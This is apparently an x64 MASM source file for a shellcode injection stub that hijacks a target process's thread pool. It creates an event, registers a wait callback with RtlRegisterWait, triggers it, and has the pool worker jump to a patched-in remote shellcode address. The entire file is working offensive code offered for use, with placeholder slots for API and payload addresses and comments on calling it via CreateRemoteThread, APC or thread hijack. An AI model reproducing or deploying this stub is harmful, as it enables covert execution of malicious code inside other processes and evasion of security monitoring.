; Flow inside target process:
;   CreateEventW(NULL, FALSE, FALSE, NULL) -> hEvent
;   RtlRegisterWait(&hWait, hEvent, MyCallback, NULL, INFINITE, WT_EXECUTEONLYONCE)
;   SetEvent(hEvent) -> triggers the wait
;   Target thread pool (ntdll!TppWorkerThread) calls MyCallback
;   MyCallback jumps to the separate remote shellcode address
;   RtlDeregisterWaitEx(hWait, INVALID_HANDLE_VALUE) cleans up
;
; Patch slots:
;   1111111111111111h -> CreateEventW
;   2222222222222222h -> RtlRegisterWait
;   3333333333333333h -> SetEvent
;   4444444444444444h -> RtlDeregisterWaitEx
;   5555555555555555h -> Remote shellcode address
;   + internal LEA displacement for MyCallback (4 bytes)


OPTION CASEMAP:NONE

.code


; Entry point (called via CreateRemoteThread / APC / hijack) - your choice

PUBLIC TP_RemoteWaitProxyInjection
TP_RemoteWaitProxyInjection PROC FRAME



    ; --- Prologue ---
    ; Save non-volatile registers used across API calls
    push rbx
    push r12
    push r13
    .pushreg rbx
    .pushreg r12
    .pushreg r13




    ; Stack layout (0x50 bytes):
    ;   [rsp+00h..1Fh] = 32-byte shadow space
    ;   [rsp+20h]      = 5th arg slot (Milliseconds)
    ;   [rsp+28h]      = 6th arg slot (Flags)
    ;   [rsp+30h]      = local hWait (8 bytes)
    ;   [rsp+38h..4Fh] = padding for 16-byte alignment
    sub rsp, 50h
    .allocstack 50h
    .endprolog




    ; hEvent = CreateEventW(NULL, FALSE, FALSE, NULL)
    xor ecx, ecx
    xor edx, edx
    xor r8d, r8d
    xor r9d, r9d
    mov rax, 1111111111111111h      ; [PATCH] CreateEventW
    call rax

    ; Preserve hEvent across subsequent calls
    mov rbx, rax




    ; RtlRegisterWait(&hWait, hEvent, MyCallback, NULL,
    ;                    INFINITE, WT_EXECUTEONLYONCE)
    mov qword ptr [rsp+30h], 0      ; local hWait = NULL

    lea rcx, [rsp+30h]              ; PHANDLE NewWaitObject
    mov rdx, rbx                    ; HANDLE Object
    lea r8, MyCallback              ; Callback (MASM auto RIP-relative)
    xor r9d, r9d                    ; Context = NULL

    mov qword ptr [rsp+20h], 0FFFFFFFFh ; Milliseconds = INFINITE
    mov qword ptr [rsp+28h], 8          ; Flags = WT_EXECUTEONLYONCE

    mov rax, 2222222222222222h      ; [PATCH] RtlRegisterWait
    call rax

    ; Save hWait in non-volatile r12
    mov r12, [rsp+30h]




    ; SetEvent(hEvent)
    mov rcx, rbx
    mov rax, 3333333333333333h      ; [PATCH] SetEvent
    call rax


    ; RtlDeregisterWaitEx(hWait, INVALID_HANDLE_VALUE)
    mov rcx, r12
    mov rdx, -1
    mov rax, 4444444444444444h      ; [PATCH] RtlDeregisterWaitEx
    call rax

    ; --- Epilogue & clean ---
    add rsp, 50h
    pop r13
    pop r12
    pop rbx
    ret



TP_RemoteWaitProxyInjection ENDP




; MyCallback - executed by the target's thread pool worker.
MyCallback PROC FRAME
    push rbx
    .pushreg rbx
    sub rsp, 20h
    .allocstack 20h
    .endprolog

    mov rax, 5555555555555555h      ; [PATCH] shellcode address
    call rax

    add rsp, 20h
    pop rbx
    ret
MyCallback ENDP

END